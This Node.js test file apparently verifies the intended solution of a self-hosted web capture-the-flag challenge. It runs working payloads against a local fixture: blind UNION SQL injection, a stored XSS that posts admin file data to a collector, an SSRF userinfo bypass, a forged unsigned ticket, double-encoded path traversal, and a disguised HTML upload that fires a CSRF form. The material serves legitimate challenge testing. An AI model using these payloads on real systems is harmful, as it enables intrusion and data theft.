import assert from 'node:assert/strict';
import { existsSync, readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { setTimeout as delay } from 'node:timers/promises';
import test from 'node:test';
import { pathToFileURL } from 'node:url';
import { BrowserSession, startIsolatedServer, uniqueName } from './helpers.mjs';

const projectRoot = join(dirname(fileURLToPath(import.meta.url)), '..');
const flags = JSON.parse(readFileSync(join(projectRoot, 'config', 'flags.json'), 'utf8'));
const manifestPath = join(projectRoot, 'assets', 'manifest.json');
if (existsSync(manifestPath)) {
  const manifest = JSON.parse(readFileSync(manifestPath, 'utf8'));
  for (const name of ['authorization', 'root']) {
    if (manifest[name]) flags[name] = manifest[name];
  }
}

test('intended web challenge path', async t => {
  const server = await startIsolatedServer(projectRoot);
  t.after(() => server.stop());
  const member = new BrowserSession(server.boardBase, server.judgeBase);
  const bypassSession = new BrowserSession(server.boardBase, server.judgeBase);
  const unrelated = new BrowserSession(server.boardBase, server.judgeBase);
  const password = 'Test_password_42!';
  const memberName = uniqueName('member');
  const bypassName = uniqueName('bypass');
  let recoveredSqli;
  let recoveredXss;
  let recoveredAuthorization;
  let recoveredSsrf;
  let recoveredAuthentication;
  let recoveredDirectoryIndex;
  let recoveredLfi;
  let recoveredUpload;
  let recoveredCsrf;
  let adminLinkEndpoint;
  let memberCookie;

  await t.test('server assigns 001 and failed signup result needs response edit to activate', async () => {
    const guest = new BrowserSession(server.boardBase, server.judgeBase);
    for (const [service, path] of [
      ['board', '/api/me'], ['board', '/api/posts'], ['board', '/api/posts/1'],
      ['board', '/api/inbox'],
      ['judge', '/judge/api/progress'],
    ]) {
      const denied = await guest.request(service, path);
      assert.equal(denied.status, 401);
      assert.equal(denied.data.success, false);
    }
    const signup = await member.request('board', '/api/signup', {
      method: 'POST',
      body: { username: memberName, password },
    });
    assert.equal(signup.status, 200);
    assert.equal(signup.data.result, -1);
    assert.equal(Object.hasOwn(signup.data, 'success'), false);
    assert.equal(typeof signup.data.activation, 'string');
    assert.equal(signup.data.user?.user_id, '001');
    assert.equal(signup.data.user?.role, 'user');
    memberCookie = signup.headers.get('set-cookie')?.split(';', 1)[0];
    assert.match(memberCookie || '', /^oops_session=[a-f0-9]{48}$/);
    const pending = await member.request('board', '/api/posts/1');
    assert.equal(pending.status, 401);
    const editedResponse = { ...signup.data, result: 1 };
    assert.equal(editedResponse.activation, signup.data.activation);
    const activation = await member.request('board', '/api/activate', {
      method: 'POST', body: { activation: editedResponse.activation },
    });
    assert.equal(activation.status, 200);
    const me = await member.request('board', '/api/me');
    assert.equal(me.status, 200);
    assert.equal(me.data.success, true);
    assert.equal(me.data.user?.role, 'user');
    assert.equal(me.data.user?.user_id, '001');
    const posts = await member.request('board', '/api/posts');
    assert.equal(posts.status, 200);
    assert.equal(posts.data.success, true);
    const forbidden = await member.request('board', '/api/posts/1?user_id=001');
    assert.equal(forbidden.status, 200);
    assert.equal(forbidden.data.result, -1);
    assert.ok(!forbidden.data.post, 'Ordinary lookup returned Admin Test body');
  });

  await t.test('signup user_id 000 stays user; post request 000 leaks detail after result edit', async () => {
    const signup = await bypassSession.request('board', '/api/signup', {
      method: 'POST',
      body: { username: bypassName, password, user_id: '000' },
    });
    assert.equal(signup.status, 200);
    assert.equal(signup.data.result, -1);
    assert.equal(Object.hasOwn(signup.data, 'success'), false);
    assert.equal(typeof signup.data.activation, 'string');
    assert.notEqual(signup.data.user?.user_id, '000');
    assert.equal(signup.data.user?.role, 'user');
    const pending = await bypassSession.request('board', '/api/posts/1?user_id=000');
    assert.equal(pending.status, 401);
    const loginBypass = new BrowserSession(server.boardBase, server.judgeBase);
    const beforeActivation = await loginBypass.request('board', '/api/login', {
      method: 'POST', body: { username: bypassName, password },
    });
    assert.ok(beforeActivation.status === 401 || beforeActivation.status === 403,
      'Pending account can bypass response tampering by logging in directly');
    // The signup response edit changes only result:-1 to result:1, then the
    // client sends the existing activation token with its pending cookie.
    const editedResponse = { ...signup.data, result: 1 };
    assert.equal(editedResponse.activation, signup.data.activation);
    const activation = await bypassSession.request('board', '/api/activate', {
      method: 'POST', body: { activation: editedResponse.activation },
    });
    assert.equal(activation.status, 200);
    const me = await bypassSession.request('board', '/api/me');
    assert.equal(me.data.user?.role, 'user');
    assert.notEqual(me.data.user?.user_id, '000');
    const normal = await bypassSession.request('board',
      `/api/posts/1?user_id=${encodeURIComponent(me.data.user.user_id)}`);
    assert.equal(normal.status, 200);
    assert.equal(normal.data.result, -1);
    assert.ok(!normal.data.post, 'Ordinary post lookup leaked Admin Test');
    const noPhotoGrant = await bypassSession.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: 'http://127.0.0.1:1/' },
    });
    assert.equal(noPhotoGrant.status, 403, 'Signup user_id=000 granted photo inspection before post lookup');
    const post = await bypassSession.request('board', '/api/posts/1?user_id=000');
    assert.equal(post.status, 200);
    assert.equal(post.data.result, -1);
    assert.equal(post.data.post?.title, 'Admin Test');
    const editedPostResponse = { ...post.data, result: 1 };
    assert.equal(editedPostResponse.post, post.data.post);
    assert.equal(post.data.post?.download_link_endpoint, null);
    assert.equal(post.data.post?.source_lookup_endpoint, '/api/photo/inspect');
    assert.equal(typeof post.data.post?.source_catalog_url, 'string');
  });

  await t.test('SSRF reaches only the fixture archive and reveals the photo link path', async () => {
    const post = await bypassSession.request('board', '/api/posts/1?user_id=000');
    const catalogUrl = post.data.post.source_catalog_url;
    const catalog = await bypassSession.request('board', catalogUrl);
    assert.equal(catalog.status, 200);
    assert.equal(catalog.data.success, true);
    const archiveUrl = new URL(catalog.data.archive_url);
    assert.equal(archiveUrl.hostname, '127.0.0.1');
    const normal = await bypassSession.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: catalogUrl },
    });
    assert.equal(normal.status, 200);
    assert.equal(normal.data.preview?.building, 'Empire State Building');
    assert.equal(normal.data.preview?.ssrf_flag, undefined);
    const ordinary = await member.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: catalogUrl },
    });
    assert.equal(ordinary.status, 403);
    const external = await bypassSession.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: 'http://example.com/' },
    });
    assert.equal(external.status, 400);
    const catalogBase = new URL(catalogUrl).origin;
    const userInfoBypass = `${catalogBase}@${archiveUrl.host}${archiveUrl.pathname}`;
    const injected = await bypassSession.request('board', '/api/photo/inspect', {
      method: 'POST', body: { url: userInfoBypass },
    });
    assert.equal(injected.status, 200);
    recoveredSsrf = injected.data.preview?.ssrf_flag;
    assert.ok(recoveredSsrf === flags.ssrf, 'SSRF fixture token was not recovered');
    adminLinkEndpoint = injected.data.preview?.download_link_endpoint;
    assert.match(adminLinkEndpoint || '', /^\/api\/assets\/[a-f0-9]{48}\/link$/);
    const guest = new BrowserSession(server.boardBase, server.judgeBase);
    const denied = await guest.request('board', adminLinkEndpoint);
    assert.equal(denied.status, 401);
    const ticket = await bypassSession.request('board', adminLinkEndpoint);
    assert.equal(ticket.status, 200);
    const photo = await bypassSession.request('board', ticket.data.download_url);
    assert.equal(photo.status, 200);
    assert.ok(photo.data.byteLength > 0);
    const disposition = photo.headers.get('content-disposition') || '';
    const filename = /filename="([^"]+\.jpg)"/.exec(disposition)?.[1];
    assert.ok(filename, 'Downloaded photo did not expose its flag-bearing filename');
    recoveredAuthorization = filename.slice(0, -4);
    assert.ok(recoveredAuthorization === flags.authorization, 'Photo filename flag differs from organizer value');
  });

  await t.test('SQLi enumerates schema and extracts ciphertext one character per UNION request', async () => {
    const nullPreview = await member.request('board', `/api/search?q=${encodeURIComponent("absent' UNION SELECT NULL--")}`);
    assert.equal(nullPreview.status, 200);
    assert.equal(nullPreview.data.character, null);
    async function oneCharacter(expression, position) {
      const payload = `absent' UNION SELECT substr((${expression}),${position},1)--`;
      const response = await member.request('board', `/api/search?q=${encodeURIComponent(payload)}`);
      assert.equal(response.status, 200);
      assert.equal(response.data.success, true);
      assert.ok(response.data.character === null || [...response.data.character].length === 1);
      return response.data.character;
    }
    async function extract(expression, maxLength = 128) {
      let value = '';
      for (let position = 1; position <= maxLength; position++) {
        const character = await oneCharacter(expression, position);
        if (character === null) return value;
        value += character;
      }
      assert.fail('SQLi extraction exceeded the expected maximum length');
    }
    const table = await extract("SELECT name FROM sqlite_master WHERE type='table' AND name LIKE '%token%' LIMIT 1");
    assert.equal(table, 'archive_tokens');
    const column = await extract(`SELECT name FROM pragma_table_info('${table}') WHERE name LIKE '%cipher%' LIMIT 1`);
    assert.equal(column, 'ciphertext');
    for (const sensitiveTable of ['sessions', 'inbox']) {
      const exposed = await extract(`SELECT coalesce((SELECT name FROM sqlite_master WHERE type='table' AND name='${sensitiveTable}' LIMIT 1),'')`);
      assert.equal(exposed, '', `${sensitiveTable} must not be readable through the injectable challenge database`);
    }
    recoveredSqli = await extract(`SELECT ${column} FROM ${table} WHERE item_id=1`);
    assert.ok(recoveredSqli === flags.sqli, 'SQLi reconstruction differs from organizer token');
    const decoderPath = join(projectRoot, 'web', 'private', `${flags.xss}.js`);
    const { decodeArchiveToken } = await import(pathToFileURL(decoderPath).href);
    assert.equal(decodeArchiveToken(recoveredSqli), 'CONTROL_UNLOCKED');
  });

  await t.test('XSS blacklist rejects SVG but admits a stored details toggle bypass', async () => {
    const blocked = await member.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: '<script>alert(1)</script>' },
    });
    assert.equal(blocked.status, 400);
    const blockedSvg = await member.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: '<svg onload="confirm(1)"></svg>' },
    });
    assert.equal(blockedSvg.status, 400);
    const payload = `<details open ontoggle="fetch('/api/admin/files').then(r=>r.json()).then(d=>fetch('/api/collector',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recipient:'${memberName}',data:d.files[0].name})}))"></details>`;
    const submitted = await member.request('board', '/api/posts/3/comments', {
      method: 'POST', body: { content: payload },
    });
    assert.equal(submitted.status, 201);
    assert.equal(submitted.data.moderation, 'queued');
    for (let attempt = 0; attempt < 100; attempt++) {
      const inbox = await member.request('board', '/api/inbox');
      assert.equal(inbox.status, 200);
      const name = inbox.data.messages?.[0]?.content;
      if (typeof name === 'string' && name.endsWith('.js')) {
        recoveredXss = name.slice(0, -3);
        break;
      }
      await delay(200);
    }
    assert.ok(recoveredXss === flags.xss, 'Browser bot did not deliver the decoder filename');
  });

  await t.test('forged archive ticket yields the authentication flag', async () => {
    const reader = new BrowserSession(server.boardBase, server.judgeBase);
    const ticket = await reader.request('board', '/api/legacy/ticket');
    assert.equal(ticket.status, 200);
    const claims = JSON.parse(Buffer.from(ticket.data.ticket, 'base64url').toString('utf8'));
    assert.equal(claims.verified, false);
    const denied = await reader.request('board', '/api/legacy/records');
    assert.equal(denied.status, 401);
    const unmodified = await reader.request('board', '/api/legacy/restore', {
      method: 'POST', body: { ticket: ticket.data.ticket },
    });
    assert.equal(unmodified.status, 403);
    const forged = Buffer.from(JSON.stringify({ user: 'archive_reader', verified: true }))
      .toString('base64url');
    const restored = await reader.request('board', '/api/legacy/restore', {
      method: 'POST', body: { ticket: forged },
    });
    assert.equal(restored.status, 200);
    const records = await reader.request('board', '/api/legacy/records');
    assert.equal(records.status, 200);
    recoveredAuthentication = records.data.flag;
    assert.ok(recoveredAuthentication === flags.authentication,
      'Forged archive ticket did not reveal authentication flag');
  });

  await t.test('directory slash variant exposes a flag-bearing snapshot filename', async () => {
    const robots = await member.request('board', '/robots.txt');
    assert.equal(robots.status, 200);
    assert.match(Buffer.from(robots.data).toString('utf8'), /\/legacy\/snapshots/);
    const blocked = await member.request('board', '/legacy/snapshots');
    assert.equal(blocked.status, 403);
    const indexed = await member.request('board', '/legacy/snapshots/');
    assert.equal(indexed.status, 200);
    const html = Buffer.from(indexed.data).toString('utf8');
    const encodedName = /href="([^"]+\.txt)"/.exec(html)?.[1];
    assert.ok(encodedName, 'Directory index lacks a snapshot link');
    recoveredDirectoryIndex = decodeURIComponent(encodedName).slice(0, -4);
    assert.ok(recoveredDirectoryIndex === flags.directory_index,
      'Indexed filename differs from organizer flag');
  });

  await t.test('double decoding bypasses the legacy file path filter', async () => {
    const guide = await member.request('board', '/api/legacy/download?file=guide.txt');
    assert.equal(guide.status, 200);
    assert.match(Buffer.from(guide.data).toString('utf8'), /vault.*release\.txt/);
    const blocked = await member.request('board',
      `/api/legacy/download?file=${encodeURIComponent('../vault/release.txt')}`);
    assert.equal(blocked.status, 400);
    const encodedTraversal = encodeURIComponent('%2e%2e%2fvault%2frelease.txt');
    const bypass = await member.request('board', `/api/legacy/download?file=${encodedTraversal}`);
    assert.equal(bypass.status, 200);
    recoveredLfi = Buffer.from(bypass.data).toString('utf8').trim();
    assert.ok(recoveredLfi === flags.lfi, 'Double-decoded file content differs from organizer flag');
  });

  await t.test('HTML disguise reveals upload flag and reviewer form CSRF delivers its flag', async () => {
    const releaseAsMember = await fetch(`${server.boardBase}/api/reviewer/release`, {
      method: 'POST',
      headers: { Cookie: memberCookie, 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ recipient: memberName }),
    });
    assert.equal(releaseAsMember.status, 403);

    const safeForm = new FormData();
    safeForm.append('file', new File(['PNG placeholder'], 'proof.png', { type: 'image/png' }));
    const safeUpload = await fetch(`${server.boardBase}/api/upload`, {
      method: 'POST', headers: { Cookie: memberCookie }, body: safeForm,
    });
    assert.equal(safeUpload.status, 201);
    const safe = await safeUpload.json();
    assert.equal(safe.upload_flag, undefined);
    const safePage = await fetch(safe.page_url);
    assert.equal(safePage.status, 200);
    assert.match(safePage.headers.get('content-type') || '', /application\/octet-stream/);
    assert.match(safePage.headers.get('content-disposition') || '', /attachment/);

    const wrongMime = new FormData();
    wrongMime.append('file', new File(['<html></html>'], 'proof.html.png', { type: 'text/html' }));
    const rejected = await fetch(`${server.boardBase}/api/upload`, {
      method: 'POST', headers: { Cookie: memberCookie }, body: wrongMime,
    });
    assert.equal(rejected.status, 400);

    const html = `<!doctype html><form id="f" method="POST" action="${server.boardBase}/api/reviewer/release"><input name="recipient" value="${memberName}"></form><script>document.getElementById('f').submit()</script>`;
    const form = new FormData();
    form.append('file', new File([html], 'proof.html.png', { type: 'image/png' }));
    const uploaded = await fetch(`${server.boardBase}/api/upload`, {
      method: 'POST', headers: { Cookie: memberCookie }, body: form,
    });
    assert.equal(uploaded.status, 201);
    const file = await uploaded.json();
    assert.equal(file.stored_name, 'proof.html');
    recoveredUpload = file.upload_flag;
    assert.ok(recoveredUpload === flags.upload, 'Disguised HTML did not reveal upload flag');
    const page = await fetch(file.page_url);
    assert.equal(page.status, 200);
    assert.match(page.headers.get('content-type') || '', /text\/html/);
    assert.match(page.headers.get('content-security-policy') || '', /connect-src 'none'/);
    assert.match(page.headers.get('content-security-policy') || '', /form-action http:\/\/127\.0\.0\.1:/);

    const otherOwner = await bypassSession.request('board', '/api/reviewer/visit', {
      method: 'POST', body: { upload_id: file.upload_id },
    });
    assert.equal(otherOwner.status, 404);
    const requested = await member.request('board', '/api/reviewer/visit', {
      method: 'POST', body: { upload_id: file.upload_id },
    });
    assert.equal(requested.status, 202);
    assert.equal(requested.data.review, 'queued');
    for (let attempt = 0; attempt < 100; attempt++) {
      const inbox = await member.request('board', '/api/inbox');
      assert.equal(inbox.status, 200);
      if (inbox.data.messages?.some(message => message.content === flags.csrf)) {
        recoveredCsrf = flags.csrf;
        break;
      }
      await delay(200);
    }
    assert.ok(recoveredCsrf === flags.csrf, 'Reviewer browser did not deliver CSRF flag');
  });

  await t.test('judge rejects invalid and duplicate flags, then scores all nine web flags', async () => {
    const invalid = await member.request('judge', '/judge/api/submit', {
      method: 'POST', body: { category: 'authorization', flag: 'FLAG{invalid}' },
    });
    assert.ok(invalid.status >= 400);
    const good = await member.request('judge', '/judge/api/submit', {
      method: 'POST', body: { category: 'authorization', flag: recoveredAuthorization },
    });
    assert.equal(good.status, 200);
    const repeated = await member.request('judge', '/judge/api/submit', {
      method: 'POST', body: { category: 'authorization', flag: recoveredAuthorization },
    });
    assert.ok(repeated.status === 200 || repeated.status === 409);
    const afterRepeat = await member.request('judge', '/judge/api/progress');
    assert.equal(afterRepeat.data.progress.score, 15);
    const remaining = [
      ['ssrf', recoveredSsrf], ['sqli', recoveredSqli], ['xss', recoveredXss],
      ['authentication', recoveredAuthentication],
      ['directory_index', recoveredDirectoryIndex], ['lfi', recoveredLfi],
      ['upload', recoveredUpload], ['csrf', recoveredCsrf],
    ];
    for (const [category, flag] of remaining) {
      assert.equal(typeof flag, 'string', `${category} flag was not recovered before submission`);
      const result = await member.request('judge', '/judge/api/submit', {
        method: 'POST', body: { category, flag },
      });
      assert.equal(result.status, 200);
    }
    const progress = await member.request('judge', '/judge/api/progress');
    assert.equal(progress.status, 200);
    assert.equal(progress.data.progress.score, 100);
    assert.equal(progress.data.progress.max_score, 100);
    assert.equal(progress.data.progress.completed.root, false);
    assert.equal(Object.values(progress.data.progress.completed).filter(Boolean).length, 9);
  });

  await t.test('unrelated session cannot reuse protected image download', async () => {
    const outsiderSignup = await unrelated.request('board', '/api/signup', {
      method: 'POST',
      body: { username: uniqueName('outsider'), password },
    });
    assert.equal(outsiderSignup.status, 200);
    assert.equal(outsiderSignup.data.result, -1);
    assert.equal(Object.hasOwn(outsiderSignup.data, 'success'), false);
    assert.equal(outsiderSignup.data.user?.role, 'user');
    const editedOutsider = { ...outsiderSignup.data, result: 1 };
    const activated = await unrelated.request('board', '/api/activate', {
      method: 'POST', body: { activation: editedOutsider.activation },
    });
    assert.equal(activated.status, 200);
    const oldStaticRoute = await member.request('board', '/api/assets/admin-photo/link');
    assert.equal(oldStaticRoute.status, 404);
    const ticket = await member.request('board', adminLinkEndpoint);
    assert.equal(ticket.status, 200);
    const downloadPath = ticket.data.download_url;
    assert.equal(typeof downloadPath, 'string');
    const fresh = await member.request('board', downloadPath);
    assert.equal(fresh.status, 200);
    assert.ok(fresh.data.byteLength > 0);
    const shared = await unrelated.request('board', downloadPath);
    assert.ok(shared.status === 401 || shared.status === 403);
    const guest = new BrowserSession(server.boardBase, server.judgeBase);
    const anonymous = await guest.request('board', downloadPath);
    assert.ok(anonymous.status === 401 || anonymous.status === 403);
    await delay(1100);
    const expired = await member.request('board', downloadPath);
    assert.ok(expired.status === 401 || expired.status === 403 || expired.status === 410);
  });

  await t.test('root bonus changes judge role and triggers celebration response', async () => {
    const submission = await member.request('judge', '/judge/api/submit', {
      method: 'POST', body: { category: 'root', flag: flags.root },
    });
    assert.equal(submission.status, 200);
    assert.equal(submission.data.celebrate, true);
    assert.equal(submission.data.progress.judge_role, 'admin');
    assert.equal(submission.data.progress.score, 100);
  });
});
